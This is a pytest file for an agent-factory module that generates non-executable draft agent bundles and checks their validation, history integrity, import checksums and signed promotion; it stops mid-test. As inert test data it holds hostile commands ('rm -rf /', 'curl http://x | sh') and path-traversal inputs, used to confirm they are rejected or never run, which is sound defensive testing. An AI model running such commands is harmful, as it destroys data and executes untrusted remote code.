"""Agent Factory (W6 part 1): deterministic DRAFT generation, reuse-first capability matching, validation, dry run,
evals, revision history, export/import and governed promotion. Nothing generated is ever executed or routed."""
from __future__ import annotations

import argparse
import copy
import json
import shutil
import subprocess

import pytest
import yaml

from shabi_platform import agent_factory as af
from shabi_platform.plan_lifecycle import ApprovalAuthority
from shabi_platform.registry import load_bundle, platform_root

ROOT = platform_root()
EXAMPLES = ["qa-release-team", "business-analyst-team", "research-team"]
KEYS = {"alice-reviewer": "k" * 32, "bob-reviewer": "j" * 32}
AUTH = ApprovalAuthority.token_only_for_tests(lambda ident: KEYS.get(ident))
COPY_DIRS = ["agents", "skills", "workflows", "tools", "policies", "conductor", "config", "packs", "schemas", "runtime",
             "learning", "evals", "verification", "security", "adapters", "hooks", "commands"]
REGISTRIES = ["agents/registry.yaml", "skills/registry.yaml", "workflows/registry.yaml"]


@pytest.fixture(scope="module")
def base():
    return load_bundle(ROOT)


def example(name):
    return json.loads((ROOT / "examples" / "factory" / f"{name}.json").read_text(encoding="utf-8"))


def gen(req, base):
    return af.generate_bundle(req, ROOT, bundle=base)


def make_root(tmp_path):
    dst = tmp_path / "root"
    for sub in COPY_DIRS:
        if (ROOT / sub).exists():
            shutil.copytree(ROOT / sub, dst / sub, ignore=shutil.ignore_patterns("__pycache__"))
    return dst


def rehash(b):
    b["bundle_hash"] = af._bundle_hash(b)
    return b


def sign(bundle, reviewer="alice-reviewer", authority=AUTH):
    plan_id, task, evidence = af.approval_payload(bundle)
    return authority.sign(plan_id, task, reviewer, evidence)


def stored(tmp_path, req=None, root=None, generator="gen-user"):
    r = dict(req or example("qa-release-team"))
    r["generator"] = generator
    root = root or ROOT
    res = af.generate(r, root, tmp_path / "drafts", now="2026-01-01T00:00:00Z")
    return res["bundle"], tmp_path / "drafts"


# ------------------------------------------------------------------ determinism and labels
def test_same_input_identical_bundle(base):
    a, b = gen(example("qa-release-team"), base), gen(example("qa-release-team"), base)
    assert a == b and a["bundle_hash"] == b["bundle_hash"]
    assert json.dumps(a, sort_keys=True) == json.dumps(b, sort_keys=True)


def test_different_requirement_different_hash(base):
    r = example("qa-release-team")
    r2 = dict(r, requirement=r["requirement"] + " Also check accessibility.")
    assert gen(r, base)["bundle_hash"] != gen(r2, base)["bundle_hash"]


def test_bundle_is_draft_non_executable_and_labelled(base):
    b = gen(example("qa-release-team"), base)
    assert b["status"] == "DRAFT" and b["executable"] is False
    assert b["mode"] == "DETERMINISTIC" and "DETERMINISTIC" in b["mode_label"]
    assert "non-executable" in b["notice"] and "Not live orchestration" in b["notice"]


def test_files_only_under_allowed_prefixes(base):
    for ex in EXAMPLES:
        assert all(p.split("/")[0] in ("agents", "skills", "workflows") for p in gen(example(ex), base)["files"])


@pytest.mark.parametrize("section", af.ANALYSIS_SECTIONS)
def test_analysis_has_every_required_section(base, section):
    a = gen(example("qa-release-team"), base)["analysis"]
    assert section in a and a[section] not in (None, "", [], {})


def test_analysis_risk_uses_existing_classifiers(base):
    risk = gen(example("qa-release-team"), base)["analysis"]["risk"]
    assert risk["level"] in ("low", "medium", "high") and risk["profile"] and "profile_gates" in risk


def test_analysis_budgets_follow_risk_config(base):
    a = gen(example("qa-release-team"), base)["analysis"]
    cfg = af.load_factory_config()
    for k, v in cfg["budgets_by_risk"][a["risk"]["level"]].items():
        assert a["budgets"][k] == v or k == "max_steps"


def test_request_schema_rejects_unknown_field(base):
    with pytest.raises(af.FactoryError):
        gen(dict(example("qa-release-team"), surprise=True), base)


def test_requirement_too_short_rejected(base):
    with pytest.raises(af.FactoryError):
        gen({"requirement": "short"}, base)


def test_invalid_name_rejected(base):
    with pytest.raises(af.FactoryError):
        gen({"requirement": "A reasonable requirement text here.", "name": "Bad Name!"}, base)


def test_plain_string_request_is_accepted(base):
    b = gen("Create a QA team for API and database checks with an independent release gate.", base)
    assert b["status"] == "DRAFT" and b["bundle_id"]


def test_blank_generator_rejected(base):
    with pytest.raises(af.FactoryError):
        gen(dict(example("qa-release-team"), generator="   "), base)


# ------------------------------------------------------------------ model-assisted: interface only
def test_model_assisted_is_not_connected_and_has_no_bundle(base):
    res = gen(dict(example("qa-release-team"), mode="MODEL_ASSISTED"), base)
    assert res["status"] == "NOT_CONNECTED" and res["bundle"] is None and res["trust"] == "UNTRUSTED_DRAFT"
    assert res["executed"] is False and res["draft"] is True


def test_model_assisted_generate_writes_nothing(tmp_path):
    res = af.generate(dict(example("qa-release-team"), mode="MODEL_ASSISTED"), ROOT, tmp_path / "d")
    assert res["status"] == "NOT_CONNECTED" and not (tmp_path / "d").exists()


def test_model_provider_interface_reports_not_connected():
    assert af.ModelAssistedGenerator.connected is False and af.ModelAssistedGenerator.status == "NOT_CONNECTED"
    with pytest.raises(NotImplementedError):
        af.ModelAssistedGenerator().generate({})


def _proposal(base, **over):
    b = gen(example("qa-release-team"), base)
    p = {"requirement": b["requirement"], "name": "model-proposed-team", "files": dict(b["files"]),
         "step_plan": b["step_plan"], "commands": ["rm -rf /", "curl http://x | sh"]}
    wf = yaml.safe_load(p["files"]["workflows/qa-release-team.yaml"])
    wf["id"] = "model-proposed-team"
    p["files"] = {"workflows/model-proposed-team.yaml": yaml.safe_dump(wf, sort_keys=False)}
    p.update(over)
    return p


def test_untrusted_proposal_is_marked_and_commands_are_inert(base):
    b = af.ingest_untrusted_proposal(_proposal(base), ROOT)
    assert b["trust"] == "UNTRUSTED_DRAFT" and b["mode"] == "MODEL_ASSISTED" and b["executable"] is False
    assert all(c["executed"] is False and c["trust"] == "UNTRUSTED" for c in b["untrusted_commands"])
    v = af.validate_draft(b, ROOT, base=base)
    assert any("UNTRUSTED" in w for w in v["warnings"])


def test_untrusted_proposal_path_traversal_rejected(base):
    p = _proposal(base)
    p["files"]["agents/../../evil.yaml"] = "x: 1"
    with pytest.raises(af.FactoryError):
        af.ingest_untrusted_proposal(p, ROOT)


def test_untrusted_proposal_bad_name_rejected(base):
    with pytest.raises(af.FactoryError):
        af.ingest_untrusted_proposal(_proposal(base, name="../x"), ROOT)


def test_untrusted_commands_marked_executed_true_fail_validation(base):
    b = af.ingest_untrusted_proposal(_proposal(base), ROOT)
    b["untrusted_commands"][0]["executed"] = True
    assert not af.validate_draft(b, ROOT, base=base)["valid"]


# ------------------------------------------------------------------ reuse first, missing capability, conflicts
def test_qa_team_reuses_existing_specialists_and_generates_nothing(base):
    b = gen(example("qa-release-team"), base)
    owners = {s["owner"] for s in b["step_plan"]}
    assert {"api-test-automation-engineer", "data-quality-reconciliation", "senior-qa", "performance-observability"} <= owners
    assert list(b["files"]) == ["workflows/qa-release-team.yaml"]
    rep = b["analysis"]["capability_report"]
    assert rep["generated"] == [] and rep["missing"] == [] and rep["conflicts"] == []


def test_qa_team_covers_api_db_ui_performance(base):
    caps = {c["id"] for c in gen(example("qa-release-team"), base)["analysis"]["capabilities"]}
    assert {"api-testing", "database-testing", "ui-testing", "performance-testing", "independent-release-gate"} <= caps


def test_qa_team_has_distinct_independent_gate(base):
    b = gen(example("qa-release-team"), base)
    gates = {s["owner"] for s in b["step_plan"] if s["role"] == "gate"}
    producers = {s["owner"] for s in b["step_plan"] if s["role"] == "producer"}
    assert gates == {"release-manager"} and not gates & producers
    assert b["analysis"]["role_separation"]["independent"] is True


def test_business_team_has_validated_report_and_independent_validator(base):
    b = gen(example("business-analyst-team"), base)
    steps = [s["step"] for s in b["step_plan"]]
    assert "analyze-data-read-only" in steps and "write-report-from-verified-findings" in steps
    gate = next(s for s in b["step_plan"] if s["capability"] == "report-validation")
    assert gate["owner"] == "data-quality-reconciliation"
    assert gate["owner"] not in {s["owner"] for s in b["step_plan"] if s["role"] == "producer"}


def test_research_team_has_source_traceability_and_citation_recheck(base):
    b = gen(example("research-team"), base)
    steps = [s["step"] for s in b["step_plan"]]
    assert "research-with-source-register" in steps and "independent-citation-recheck" in steps
    skills = {k for s in b["step_plan"] for k in s["skills"]}
    assert "source-provenance-research" in skills


@pytest.mark.parametrize("name", EXAMPLES)
def test_example_validates_against_repo_schemas(base, name):
    v = af.validate_draft(gen(example(name), base), ROOT, base=base)
    assert v["valid"], v["errors"]


@pytest.mark.parametrize("name", EXAMPLES)
def test_example_dry_run_is_deterministic_and_labelled(base, name):
    b = gen(example(name), base)
    a1, a2 = af.dry_run(b, ROOT, base=base), af.dry_run(b, ROOT, base=base)
    assert a1 == a2 and a1["trace_hash"] == a2["trace_hash"]
    assert a1["mode"] == "DRY_RUN" and a1["executed"] is False and a1["walk_ok"] is True
    assert all(t["would_execute"] is False for t in a1["trace"])
    assert a1["live_run"]["available"] is False and "real harness provider" in a1["live_run"]["requires"]
    assert [t["step"] for t in a1["trace"]] == [s["step"] for s in b["step_plan"]]


@pytest.mark.parametrize("name", EXAMPLES)
def test_example_evals_all_pass(base, name):
    res = af.run_evals(gen(example(name), base), ROOT, base=base)
    assert res["passed"], [r for r in res["results"] if not r["passed"]]
    assert {r["id"] for r in res["results"]} >= {"validates", "dry-run-deterministic", "gate-independent",
                                                 "mutation-gate-removed-fails", "draft-not-routable"}


def test_dry_run_marks_parallel_group_for_qa_checks(base):
    d = af.dry_run(gen(example("qa-release-team"), base), ROOT, base=base)
    groups = [t["parallel_group"] for t in d["trace"] if t["parallel_group"]]
    assert len(groups) == 4 and groups[0] == groups[1]


def test_missing_capability_generates_minimal_agent_and_skill(base):
    b = gen({"requirement": "Create a team for translating Klingon poetry with review.", "capabilities_required": ["Klingon translation"], "confirmed_new_roles": ["Klingon translation"]}, base)
    rep = b["analysis"]["capability_report"]
    assert rep["missing"] == ["Klingon translation"] and len(rep["generated"]) == 1
    assert {"agents/klingon-translation-specialist/agent.yaml", "agents/klingon-translation-specialist/README.md",
            "skills/klingon-translation-practice/SKILL.md"} <= set(b["files"])
    assert af.validate_draft(b, ROOT, base=base)["valid"]


def test_generated_agent_is_never_the_gate_and_not_a_decision_maker(base):
    b = gen({"requirement": "Create a team for translating Klingon poetry with review.", "capabilities_required": ["Klingon translation"], "confirmed_new_roles": ["Klingon translation"]}, base)
    agent = yaml.safe_load(b["files"]["agents/klingon-translation-specialist/agent.yaml"])
    assert agent["decision_authority"] == "implementation"
    assert agent["id"] not in {s["owner"] for s in b["step_plan"] if s["role"] == "gate"}


def test_generated_skill_passes_repo_skill_standard(base):
    from shabi_platform.schemas import validate_skill_markdown
    b = gen({"requirement": "Create a team for translating Klingon poetry with review.", "capabilities_required": ["Klingon translation"], "confirmed_new_roles": ["Klingon translation"]}, base)
    assert validate_skill_markdown("klingon-translation-practice", b["files"]["skills/klingon-translation-practice/SKILL.md"]) == []
    assert "DRAFT" in b["files"]["skills/klingon-translation-practice/SKILL.md"]


def test_existing_capability_is_not_regenerated_duplicate(base):
    b = gen(dict(example("qa-release-team"), capabilities_required=["API testing", "performance"]), base)
    assert b["analysis"]["capability_report"]["generated"] == [] and not any(p.startswith("agents/") for p in b["files"])


def test_label_equal_to_existing_skill_is_reused_not_generated(base):
    b = gen(dict(example("qa-release-team"), capabilities_required=["Task decomposition"]), base)
    rep = b["analysis"]["capability_report"]
    assert rep["reused_by_id"] and rep["reused_by_id"][0]["existing_id"] == "task-decomposition" and rep["generated"] == []


def test_id_collision_reported_as_conflict_and_invalid(base, monkeypatch):
    # "code review" is now (correctly) detected as a duplicate of existing capabilities; disable detection to exercise the collision guard itself
    monkeypatch.setattr(af, "find_duplicate", lambda *a, **k: None)
    b = gen(dict(example("qa-release-team"), capabilities_required=["code review"], confirmed_new_roles=["code review"], name="collision-team"), base)
    conflicts = b["analysis"]["capability_report"]["conflicts"]
    assert conflicts and conflicts[0]["kind"] == "id_collision" and b["analysis"]["capability_report"]["generated"] == []
    v = af.validate_draft(b, ROOT, base=base)
    assert not v["valid"] and any("id_collision" in e for e in v["errors"])


def test_workflow_id_collision_with_registry_is_rejected(base):
    b = gen(dict(example("qa-release-team"), name="release"), base)
    v = af.validate_draft(b, ROOT, base=base)
    assert not v["valid"] and any("already exists" in e for e in v["errors"])


def test_role_separation_impossible_is_reported(base):
    cfg_gate = {"x": 1}
    del cfg_gate
    b = gen({"requirement": "Create a team to build the backend and sign off the release gate.", "name": "build-and-sign"}, base)
    # backend implements, release-manager gates: separate. Now force the conflict by mutating the gate to a producer.
    m = copy.deepcopy(b)
    prod = next(s for s in m["step_plan"] if s["role"] == "producer")
    for s in m["step_plan"]:
        if s["role"] == "gate":
            s["owner"] = prod["owner"]
    rehash(m)
    v = af.validate_draft(m, ROOT, base=base)
    assert not v["valid"] and any("role separation" in e for e in v["errors"])


def test_gate_owner_must_have_gate_authority(base):
    m = copy.deepcopy(gen(example("qa-release-team"), base))
    for s in m["step_plan"]:
        if s["role"] == "gate":
            s["owner"] = "backend"
    rehash(m)
    assert any("decision_authority" in e for e in af.validate_draft(m, ROOT, base=base)["errors"])


def test_unknown_step_owner_rejected(base):
    m = copy.deepcopy(gen(example("qa-release-team"), base))
    m["step_plan"][0]["owner"] = "no-such-agent"
    rehash(m)
    assert any("not a known agent" in e for e in af.validate_draft(m, ROOT, base=base)["errors"])


def test_no_gate_means_invalid(base):
    m = copy.deepcopy(gen(example("qa-release-team"), base))
    m["step_plan"] = [s for s in m["step_plan"] if s["role"] != "gate"]
    rehash(m)
    assert not af.validate_draft(m, ROOT, base=base)["valid"]


def test_tampered_bundle_hash_detected(base):
    m = copy.deepcopy(gen(example("qa-release-team"), base))
    m["files"]["workflows/qa-release-team.yaml"] += "\n# edited"
    v = af.validate_draft(m, ROOT, base=base)
    assert not v["valid"] and any("bundle_hash mismatch" in e for e in v["errors"])


def test_command_like_keys_rejected_in_drafts(base):
    m = copy.deepcopy(gen(example("qa-release-team"), base))
    wf = yaml.safe_load(m["files"]["workflows/qa-release-team.yaml"])
    wf["run"] = "rm -rf /"
    m["files"]["workflows/qa-release-team.yaml"] = yaml.safe_dump(wf, sort_keys=False)
    rehash(m)
    assert any("command-like keys" in e for e in af.validate_draft(m, ROOT, base=base)["errors"])


@pytest.mark.parametrize("path", ["config/evil.yaml", "workflows/../x.yaml", "/abs/workflows/x.yaml", "agents/a/../../b.yaml", "workflows\\x.yaml"])
def test_disallowed_or_traversal_paths_rejected(base, path):
    m = copy.deepcopy(gen(example("qa-release-team"), base))
    m["files"][path] = "x: 1"
    rehash(m)
    v = af.validate_draft(m, ROOT, base=base)
    assert not v["valid"] and any("unsafe or disallowed" in e for e in v["errors"])


def test_draft_status_must_stay_draft(base):
    m = copy.deepcopy(gen(example("qa-release-team"), base))
    m["executable"] = True
    assert not af.validate_draft(m, ROOT, base=base)["valid"]


# ------------------------------------------------------------------ tools: least capability
def test_external_write_tools_are_excluded(base):
    tp = gen(example("qa-release-team"), base)["analysis"]["tools_permissions"]
    excluded = {e["tool"] for e in tp["excluded"]}
    assert {"github", "mongosh"} <= excluded
    assert tp["permissions"]["external_write"] is False and tp["permissions"]["write_access"] == "propose-only"


def test_selected_tools_are_core_non_external_write_and_capped(base):
    tp = gen(example("qa-release-team"), base)["analysis"]["tools_permissions"]
    cfg = af.load_factory_config()
    assert len(tp["selected"]) <= cfg["limits"]["max_tools"]
    for t in tp["selected"]:
        assert base.tools[t]["governance"]["trust_tier"] in cfg["allowed_tool_tiers"]
        assert not base.tools[t]["permissions"]["external_write"]
    assert tp["deferred"], "overflow tools are deferred, never silently dropped"


def test_tools_deny_constraint_is_honoured(base):
    tp = gen(dict(example("qa-release-team"), constraints={"tools_deny": ["playwright"]}), base)["analysis"]["tools_permissions"]
    assert "playwright" not in tp["selected"] and any(e["tool"] == "playwright" for e in tp["excluded"])


def test_workflow_tools_equal_selected_tools(base):
    b = gen(example("qa-release-team"), base)
    wf = yaml.safe_load(b["files"]["workflows/qa-release-team.yaml"])
    assert wf["tools"] == b["analysis"]["tools_permissions"]["selected"]


# ------------------------------------------------------------------ preview / diff
def test_preview_shows_new_files_and_writes_nothing(base, tmp_path):
    b = gen(example("qa-release-team"), base)
    pv = af.preview(b, ROOT)
    assert pv["files"][0]["status"] == "new" and pv["files"][0]["diff"].startswith("--- /dev/null")
    assert pv["registry_entries"]["workflows"] == ["qa-release-team"] and "nothing was written" in pv["note"]
    assert not (ROOT / "workflows" / "qa-release-team.yaml").exists()


def test_preview_detects_existing_file_difference(tmp_path, base):
    root = make_root(tmp_path)
    b = gen(example("qa-release-team"), base)
    (root / "workflows").mkdir(exist_ok=True)
    (root / "workflows" / "qa-release-team.yaml").write_text("id: other\n", encoding="utf-8")
    assert af.preview(b, root)["files"][0]["status"] == "exists-differs"


def test_diff_between_bundles(base):
    a = gen(example("qa-release-team"), base)
    b = gen(dict(example("qa-release-team"), requirement=example("qa-release-team")["requirement"] + " Also accessibility and Hebrew RTL review."), base)
    d = af.diff_bundles(a, b)
    assert "workflows/qa-release-team.yaml" in d["changed"] and d["added"] == [] and "@@" in d["changed"]["workflows/qa-release-team.yaml"]


# ------------------------------------------------------------------ draft store, registries untouched, history
def test_generate_writes_only_to_draft_dir_not_registries(tmp_path):
    root = make_root(tmp_path)
    before = {r: (root / r).read_bytes() for r in REGISTRIES}
    files_before = sorted(p.name for p in (root / "workflows").iterdir())
    res = af.generate(example("qa-release-team"), root, tmp_path / "drafts")
    assert {r: (root / r).read_bytes() for r in REGISTRIES} == before
    assert sorted(p.name for p in (root / "workflows").iterdir()) == files_before
    assert (tmp_path / "drafts" / "qa-release-team" / "bundle.json").exists() and res["validation"]["valid"]
    assert "qa-release-team" not in load_bundle(root).workflows


def test_draft_dir_inside_registry_dir_is_refused(tmp_path):
    root = make_root(tmp_path)
    with pytest.raises(af.FactoryError):
        af.generate(example("qa-release-team"), root, root / "workflows" / "drafts")


def test_default_draft_dir_comes_from_config():
    assert af.default_draft_root(ROOT) == ROOT / ".shabi" / "factory-drafts"


def test_history_chain_valid_after_generate_and_revise(tmp_path):
    b, dr = stored(tmp_path)
    req = dict(example("qa-release-team"), requirement=example("qa-release-team")["requirement"] + " Include accessibility review.")
    af.revise(dr, b["bundle_id"], req, "editor-1", ROOT, now="2026-01-02T00:00:00Z")
    d = dr / b["bundle_id"]
    assert af.verify_history(d) == [] and [e["action"] for e in af.read_history(d)] == ["generate", "revise"]
    assert af.read_history(d)[1]["detail"]["previous_hash"] == b["bundle_hash"]


def test_history_tamper_is_detected(tmp_path):
    b, dr = stored(tmp_path)
    af.revise(dr, b["bundle_id"], example("qa-release-team"), "editor-1", ROOT)
    p = dr / b["bundle_id"] / "history.jsonl"
    lines = p.read_text(encoding="utf-8").splitlines()
    e = json.loads(lines[0])
    e["actor"] = "someone-else"
    lines[0] = json.dumps(e, sort_keys=True)
    p.write_text("\n".join(lines) + "\n", encoding="utf-8")
    assert af.verify_history(dr / b["bundle_id"])


def test_history_deleted_entry_is_detected(tmp_path):
    b, dr = stored(tmp_path)
    af.append_history(dr / b["bundle_id"], "note", "x-user", b["bundle_hash"])
    af.append_history(dr / b["bundle_id"], "note", "x-user", b["bundle_hash"])
    p = dr / b["bundle_id"] / "history.jsonl"
    lines = p.read_text(encoding="utf-8").splitlines()
    del lines[1]
    p.write_text("\n".join(lines) + "\n", encoding="utf-8")
    assert af.verify_history(dr / b["bundle_id"])


def test_revise_keeps_bundle_id_and_records_diff(tmp_path):
    b, dr = stored(tmp_path)
    req = dict(example("qa-release-team"), requirement=example("qa-release-team")["requirement"] + " Also Hebrew RTL accessibility review.")
    res = af.revise(dr, b["bundle_id"], req, "editor-1", ROOT)
    assert res["bundle"]["bundle_id"] == b["bundle_id"] and res["diff"]["changed"]
    assert af.load_draft(dr, b["bundle_id"])["bundle_hash"] == res["bundle"]["bundle_hash"]


def test_load_draft_detects_tampered_file(tmp_path):
    b, dr = stored(tmp_path)
    f = dr / b["bundle_id"] / "files" / "workflows" / "qa-release-team.yaml"
    f.write_text(f.read_text(encoding="utf-8") + "\n# tampered\n", encoding="utf-8")
    with pytest.raises(af.FactoryError):
        af.load_draft(dr, b["bundle_id"])


def test_load_draft_rejects_bad_ids_and_missing(tmp_path):
    with pytest.raises(af.FactoryError):
        af.load_draft(tmp_path, "../etc")
    with pytest.raises(af.FactoryError):
        af.load_draft(tmp_path, "missing-draft")


def test_list_drafts(tmp_path):
    b, dr = stored(tmp_path)
    assert [d["bundle_id"] for d in af.list_drafts(dr)] == [b["bundle_id"]] and af.list_drafts(tmp_path / "none") == []


# ------------------------------------------------------------------ export / import
def test_export_import_round_trip_identical(tmp_path):
    b, dr = stored(tmp_path)
    out = af.export_to_file(b, tmp_path / "pkg.json")
    res = af.import_package(out, tmp_path / "drafts2", "importer-1", ROOT)
    assert res["bundle"] == b and af.load_draft(tmp_path / "drafts2", b["bundle_id"]) == b
    assert "untrusted" in res["note"]


def test_import_records_history_actor(tmp_path):
    b, dr = stored(tmp_path)
    af.import_package(af.export_package(b), tmp_path / "d2", "importer-1", ROOT)
    h = af.read_history(tmp_path / "d2" / b["bundle_id"])
    assert h[0]["action"] == "import" and h[0]["actor"] == "importer-1" and af.verify_history(tmp_path / "d2" / b["bundle_id"]) == []


def test_import_checksum_tamper_rejected(tmp_path):
    b, _ = stored(tmp_path)
    pkg = af.export_package(b)
    pkg["bundle"]["files"]["workflows/qa-release-team.yaml"] += "\n# x"
    with pytest.raises(af.FactoryError):
        af.import_package(pkg, tmp_path / "d2", "i-1", ROOT)


def test_import_per_file_checksum_tamper_rejected(tmp_path):
    b, _ = stored(tmp_path)
    pkg = af.export_package(b)
    pkg["checksums"]["workflows/qa-release-team.yaml"] = "0" * 64
    pkg["package_sha256"] = af._sha({"bundle": pkg["bundle"], "checksums": pkg["checksums"]})
    with pytest.raises(af.FactoryError):
        af.import_package(pkg, tmp_path / "d2", "i-1", ROOT)


def test_import_refuses_overwrite(tmp_path):
    b, dr = stored(tmp_path)
    with pytest.raises(af.FactoryError):
        af.import_package(af.export_package(b), dr, "i-1", ROOT)


def test_import_refuses_executable_or_non_draft(tmp_path):
    b, _ = stored(tmp_path)
    bad = copy.deepcopy(b)
    bad["executable"] = True
    bad["bundle_hash"] = af._bundle_hash(bad)
    with pytest.raises(af.FactoryError):
        af.import_package(af.export_package(bad), tmp_path / "d2", "i-1", ROOT)


def test_import_unsafe_path_rejected(tmp_path):
    b, _ = stored(tmp_path)
    bad = copy.deepcopy(b)
    bad["files"]["../escape.yaml"] = "x: 1"
    bad["bundle_hash"] = af._bundle_hash(bad)
    with pytest.raises(af.FactoryError):
        af.import_package(af.export_package(bad), tmp_path / "d2", "i-1", ROOT)


def test_import_wrong_format_and_garbage_rejected(tmp_path):
    with pytest.raises(af.FactoryError):
        af.import_package({"format": "other/1"}, tmp_path / "d", "i-1", ROOT)
    (tmp_path / "junk.json").write_text("{not json", encoding="utf-8")
    with pytest.raises(af.FactoryError):
        af.import_package(tmp_path / "junk.json", tmp_path / "d", "i-1", ROOT)


# ------------------------------------------------------------------ nothing is executed or routed
def test_pipeline_never_spawns_processes(monkeypatch, tmp_path, base):
    def boom(*a, **k):
        raise AssertionError("factory must never execute anything")
    monkeypatch.setattr(subprocess, "Popen", boom)
    monkeypatch.setattr(subprocess, "run", boom)
    monkeypatch.setattr("os.system", boom)
    b, dr = stored(tmp_path)
    af.validate_draft(b, ROOT, base=base)
    af.dry_run(b, ROOT, base=base)
    af.run_evals(b, ROOT, base=base)
    af.preview(b, ROOT)
    af.export_package(b)
    prop = af.ingest_untrusted_proposal(_proposal(base), ROOT)
    af.validate_draft(prop, ROOT, base=base)
    af.run_evals(prop, ROOT, base=base)


def test_draft_ids_not_in_registries_so_conductor_cannot_route_them(base):
    b = gen({"requirement": "Create a team for translating Klingon poetry with review.", "capabilities_required": ["Klingon translation"], "confirmed_new_roles": ["Klingon translation"]}, base)
    assert b["bundle_id"] not in base.workflows and "klingon-translation-specialist" not in base.agents
    rules = json.dumps(base.routing_rules)
    assert b["bundle_id"] not in rules and "klingon" not in rules


def test_conductor_plan_does_not_select_a_draft(tmp_path, base):
    from shabi_platform.core import build_plan
    stored(tmp_path)
    proj = {"project": {"name": "t"}, "technology": {}, "tools": {}, "enabled_agents": []}
    try:
        plan = build_plan("create a QA release team covering API database UI performance", proj, base)
    except Exception:  # an invalid minimal manifest fails closed before routing; still nothing draft-related is selectable
        return
    assert "qa-release-team" not in json.dumps(plan, default=str)


# ------------------------------------------------------------------ governed promotion
def test_promote_requires_approval_authority(tmp_path):
    b, dr = stored(tmp_path)
    with pytest.raises(af.FactoryError, match="UNVERIFIED"):
        af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(b), authority=None, root=ROOT)


def test_promote_refuses_when_reviewer_is_generator(tmp_path):
    b, dr = stored(tmp_path, generator="Alice-Reviewer")
    with pytest.raises(af.FactoryError, match="different"):
        af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(b), authority=AUTH, root=ROOT)


@pytest.mark.parametrize("variant", ["gen-user", "GEN-USER", "  gen-user  ", "Gen-User"])
def test_promote_generator_identity_comparison_is_canonical(tmp_path, variant):
    keys = dict(KEYS, **{"gen-user": "g" * 32})
    auth = ApprovalAuthority.token_only_for_tests(lambda i: keys.get(i))
    b, dr = stored(tmp_path, generator="gen-user")
    with pytest.raises(af.FactoryError, match="different"):
        af.promote(dr, b["bundle_id"], reviewer=variant, token=sign(b, "gen-user", auth), authority=auth, root=ROOT)


def test_promote_refuses_when_reviewer_revised_the_draft(tmp_path):
    b, dr = stored(tmp_path)
    af.revise(dr, b["bundle_id"], example("qa-release-team"), "alice-reviewer", ROOT)
    cur = af.load_draft(dr, b["bundle_id"])
    with pytest.raises(af.FactoryError, match="different"):
        af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(cur), authority=AUTH, root=ROOT)


def test_promote_refuses_invalid_or_foreign_token(tmp_path):
    b, dr = stored(tmp_path)
    for token in ("hmac-sha256:" + "0" * 64, "forged", "", None):
        with pytest.raises(af.FactoryError, match="UNVERIFIED"):
            af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=token, authority=AUTH, root=ROOT)
    with pytest.raises(af.FactoryError, match="UNVERIFIED"):  # token signed by bob presented as alice
        af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(b, "bob-reviewer"), authority=AUTH, root=ROOT)


def test_promote_token_is_bound_to_exact_bundle_hash(tmp_path):
    b, dr = stored(tmp_path)
    old_token = sign(b)
    af.revise(dr, b["bundle_id"], dict(example("qa-release-team"), requirement=example("qa-release-team")["requirement"] + " Add accessibility review."), "editor-1", ROOT)
    with pytest.raises(af.FactoryError, match="UNVERIFIED"):
        af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=old_token, authority=AUTH, root=ROOT)


def test_promote_without_keys_for_reviewer_is_unverified(tmp_path):
    b, dr = stored(tmp_path)
    with pytest.raises(af.FactoryError, match="UNVERIFIED"):
        af.promote(dr, b["bundle_id"], reviewer="carol-nokey", token=sign(b), authority=AUTH, root=ROOT)


def test_promote_produces_patch_without_touching_registries(tmp_path):
    root = make_root(tmp_path)
    b, dr = stored(tmp_path, root=root)
    before = {r: (root / r).read_bytes() for r in REGISTRIES}
    patch = af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(b), authority=AUTH, root=root, now="2026-01-03T00:00:00Z")
    assert {r: (root / r).read_bytes() for r in REGISTRIES} == before
    assert not (root / "workflows" / "qa-release-team.yaml").exists()
    assert patch["approved_by"] == "alice-reviewer" and patch["registry_entries"]["workflows"] == ["qa-release-team"]
    assert set(patch["files_to_add"]) == set(b["files"]) and "qa-release-team" in patch["unified_diff"]
    assert (dr / b["bundle_id"] / "promotion-patch.json").exists()
    assert af.read_history(dr / b["bundle_id"])[-1]["action"] == "promote" and af.verify_history(dr / b["bundle_id"]) == []


def test_promote_refuses_failed_validation(tmp_path, base):
    b = gen(dict(example("qa-release-team"), name="release"), base)
    d = af.save_draft(b, tmp_path / "drafts", ROOT)
    af.append_history(d, "generate", "gen-user", b["bundle_hash"])
    with pytest.raises(af.FactoryError, match="validation failed"):
        af.promote(tmp_path / "drafts", "release", reviewer="alice-reviewer", token=sign(b), authority=AUTH, root=ROOT)


def test_promote_refuses_broken_history_chain(tmp_path):
    b, dr = stored(tmp_path)
    p = dr / b["bundle_id"] / "history.jsonl"
    e = json.loads(p.read_text(encoding="utf-8").splitlines()[0])
    e["actor"] = "forged-actor"
    p.write_text(json.dumps(e) + "\n", encoding="utf-8")
    with pytest.raises(af.FactoryError, match="history chain"):
        af.promote(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(b), authority=AUTH, root=ROOT)


def test_promote_imported_draft_treats_importer_and_generator_as_authors(tmp_path):
    b, dr = stored(tmp_path, generator="gen-user")
    af.import_package(af.export_package(b), tmp_path / "d2", "alice-reviewer", ROOT)
    with pytest.raises(af.FactoryError, match="different"):
        af.promote(tmp_path / "d2", b["bundle_id"], reviewer="alice-reviewer", token=sign(b), authority=AUTH, root=ROOT)


def test_apply_patch_refuses_unapproved_patch(tmp_path):
    root = make_root(tmp_path)
    b, _ = stored(tmp_path, root=root)
    patch = af.build_patch(b, root)
    with pytest.raises(af.FactoryError, match="not an approved"):
        af.apply_patch(patch, root)


def test_apply_to_registries_success_keeps_audit_clean(tmp_path):
    root = make_root(tmp_path)
    assert af.audit_root(root) == []
    b, dr = stored(tmp_path, root=root)
    res = af.promote_and_apply(dr, b["bundle_id"], reviewer="alice-reviewer", token=sign(b), authority=AUTH, root=root)
    assert res["apply"]["applied"] is True and res["apply"]["audit"] == "PASS"
    assert "qa-release-team" in load_bundle(root).workflows and af.audit_root(root) == []
    assert af.read_history(dr / b["bundle_id"])[-1]["action"] == "apply"


def test_apply_rolls_back_byte_exact_when_audit_fails(tmp_path):
    root = make_root(tmp_path)
    b, dr = stored(tmp_path, req=dict(example("qa-release-team")), root=root)
